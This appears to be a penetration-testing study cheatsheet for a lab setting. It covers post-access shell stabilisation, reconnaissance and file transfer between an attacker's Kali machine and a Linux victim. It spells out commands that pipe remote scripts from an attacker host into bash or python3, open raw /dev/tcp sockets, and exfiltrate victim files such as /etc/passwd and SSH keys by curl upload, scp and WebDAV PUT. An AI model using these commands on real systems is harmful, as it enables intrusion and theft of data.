# Linux File Transfers & Post-Initial Access Cheatsheet

## Quick Placeholder Guide
* `<ATTACK_IP>`: Your Kali VPN (`tun0`) or local lab IP address (e.g., `10.10.14.x` or `127.0.0.1`).
* `<TARGET_IP>`: The target Linux machine's IP address.
* `<PORT>`: Port number (e.g., `80`, `443`, `8000`, `8080`, or `22`).
* `<FILE_NAME>` / `<OUTPUT_FILE_NAME>`: Exact file name with extension (e.g., `linpeas.sh`, `id_rsa`, `shell.elf`).
* `<TARGET_SAVE_PATH>`: Destination folder on target Linux (e.g., `/tmp` or `/dev/shm`).
* `<TARGET_FILE_PATH>`: Full path of the file on target Linux to download/upload (e.g., `/etc/passwd`).
* `<USERNAME>`: SSH username on Kali or Target (e.g., `kali` or `htb-student`).
* `<BASE64_STRING>`: The single-line encoded text string generated from a file.

---

## Part 1: Post-Initial Access Checklist (Before File Transfer)

### 1. Stabilize Your Shell (Do Not Lose Access)
**Victim (Linux — Spawn Full TTY):**
```bash
python3 -c 'import pty; pty.spawn("/bin/bash")'
```

### 2. Check Who & Where You Are (Situational Awareness)
**Victim (Linux):**
```bash
whoami && id && hostname && pwd
```

**Victim (Windows):**
```cmd
whoami /all & hostname & cd
```

### 3. Check OS & Architecture (32-bit vs 64-bit)
**Victim (Linux):**
```bash
uname -a && cat /etc/os-release
```

**Victim (Windows):**
```cmd
systeminfo | findstr /B /C:"OS Name" /C:"OS Version" /C:"System Type"
```

### 4. Find a Writable Folder (Where to Save Tools)
**Victim (Linux):**
```bash
cd /tmp
```

**Victim (Windows):**
```cmd
cd C:\Users\Public
```

### 5. Check Available Transfer Tools on Target
**Victim (Linux):**
```bash
which wget curl python3 nc scp base64
```

**Victim (Windows):**
```cmd
where powershell certutil curl bitsadmin ftp
```

### 6. Test Outbound Connection to Attacker Machine
**Attacker (Kali — Start Temporary Listener):**
```bash
python3 -m http.server 80
```

**Victim (Linux — Test HTTP Reachability):**
```bash
curl -I http://<ATTACK_IP>
```

**Victim (Windows — Test HTTP Reachability):**
```powershell
iwr http://<ATTACK_IP> -UseBasicParsing
```

---

## Part 2: Download Methods (Attacker Kali $\rightarrow$ Victim Linux)

### A. Base64 Encoding / Decoding (No Network Server Needed)
**Attacker (Kali — Check MD5 Hash & Encode File):**
```bash
md5sum <FILE_NAME>
cat <FILE_NAME> | base64 -w 0; echo
```

**Victim (Linux — Decode File & Verify MD5 Hash):**
```bash
echo -n '<BASE64_STRING>' | base64 -d > <OUTPUT_FILE_NAME>
md5sum <OUTPUT_FILE_NAME>
```

**Victim (Linux — Extract `.zip` Without `unzip` Installed):**
```bash
python3 -m zipfile -e <ARCHIVE_NAME>.zip .
```

### B. Web Downloads (`wget` & `curl`)
**Attacker (Kali — Start HTTP Server inside file's folder):**
```bash
python3 -m http.server <PORT>
```

**Victim (Linux — Download using `wget` with capital `-O`):**
```bash
wget http://<ATTACK_IP>:<PORT>/<FILE_NAME> -O <TARGET_SAVE_PATH>/<FILE_NAME>
```

**Victim (Linux — Download using `curl` with lowercase `-o`):**
```bash
curl -o <TARGET_SAVE_PATH>/<FILE_NAME> http://<ATTACK_IP>:<PORT>/<FILE_NAME>
```

### C. Fileless Execution in RAM (Pipes — No Disk Footprint)
**Attacker (Kali — Host `.sh` or `.py` script via HTTP Server):**
```bash
python3 -m http.server <PORT>
```

**Victim (Linux — Run Bash Script Directly in Memory):**
```bash
curl -s http://<ATTACK_IP>:<PORT>/<SCRIPT_NAME>.sh | bash
```

**Victim (Linux — Run Python Script Directly in Memory):**
```bash
wget -qO- http://<ATTACK_IP>:<PORT>/<SCRIPT_NAME>.py | python3
```

### D. Bash `/dev/tcp` (When `wget`, `curl`, and `python` are Missing)
**Attacker (Kali — Host file via HTTP Server):**
```bash
python3 -m http.server <PORT>
```

**Victim (Linux — Open Raw TCP Socket, Send HTTP GET & Read Output):**
```bash
exec 3<>/dev/tcp/<ATTACK_IP>/<PORT>
echo -e "GET /<FILE_NAME> HTTP/1.1\n\n">&3
cat <&3
```

### E. SSH / SCP Download (Port 22)
**Attacker (Kali — Enable & Start SSH Server):**
```bash
sudo systemctl enable ssh
sudo systemctl start ssh
```

**Victim (Linux — Pull File from Kali via `scp`):**
```bash
scp <USERNAME>@<ATTACK_IP>:/<KALI_FILE_PATH>/<FILE_NAME> .
```

---

## Part 3: Upload / Exfiltration Methods (Victim Linux $\rightarrow$ Attacker Kali)

### A. Base64 Exfiltration (Copy-Paste via Existing Shell)
**Victim (Linux — Check Hash & Encode File):**
```bash
md5sum <TARGET_FILE_PATH>
cat <TARGET_FILE_PATH> | base64 -w 0; echo
```

**Attacker (Kali — Decode File & Verify Hash):**
```bash
echo -n '<BASE64_STRING>' | base64 -d > <OUTPUT_FILE_NAME>
md5sum <OUTPUT_FILE_NAME>
```

### B. HTTPS Web Upload (`uploadserver` + `curl`)
**Attacker (Kali — Install `uploadserver`, Create SSL Cert & Start HTTPS Server):**
```bash
sudo python3 -m pip install --user uploadserver
openssl req -x509 -out server.pem -keyout server.pem -newkey rsa:2048 -nodes -sha256 -subj '/CN=server'
mkdir https && cd https
sudo python3 -m uploadserver 443 --server-certificate ~/server.pem
```

**Victim (Linux — Upload Single or Multiple Files via `curl`):**
```bash
curl -X POST https://<ATTACK_IP>/upload -F 'files=@<TARGET_FILE_PATH_1>' -F 'files=@<TARGET_FILE_PATH_2>' --insecure
```

### C. Host a Mini Web Server on Victim (Pull Loot to Kali)
**Victim (Linux — Start Temporary Web Server using any available tool):**
```bash
# Python 3
python3 -m http.server <PORT>

# Python 2.7
python2.7 -m SimpleHTTPServer <PORT>

# PHP
php -S 0.0.0.0:<PORT>

# Ruby
ruby -run -ehttpd . -p<PORT>
```

**Attacker (Kali — Download Loot File from Victim):**
```bash
wget http://<TARGET_IP>:<PORT>/<FILE_NAME>
```

### D. SCP Upload (Push Loot Over SSH Port 22)
**Attacker (Kali — Ensure SSH Service is Running):**
```bash
sudo systemctl start ssh
```

**Victim (Linux — Push File Directly to Kali):**
```bash
scp <TARGET_FILE_PATH> <USERNAME>@<ATTACK_IP>:/<KALI_SAVE_PATH>/
```

### E. Nginx WebDAV (`PUT` Method) + `curl -T`
**Attacker (Kali — Configure `/etc/nginx/sites-available/upload.conf` & Restart Nginx):**
```nginx
server {
    listen 8080;
    location /upload/ {
        root /var/www/uploads;
        dav_methods PUT;
    }
}
```

**Victim (Linux — Upload File via HTTP `PUT`):**
```bash
curl -T <TARGET_FILE_PATH> http://<ATTACK_IP>:8080/upload/<OUTPUT_FILE_NAME>
```
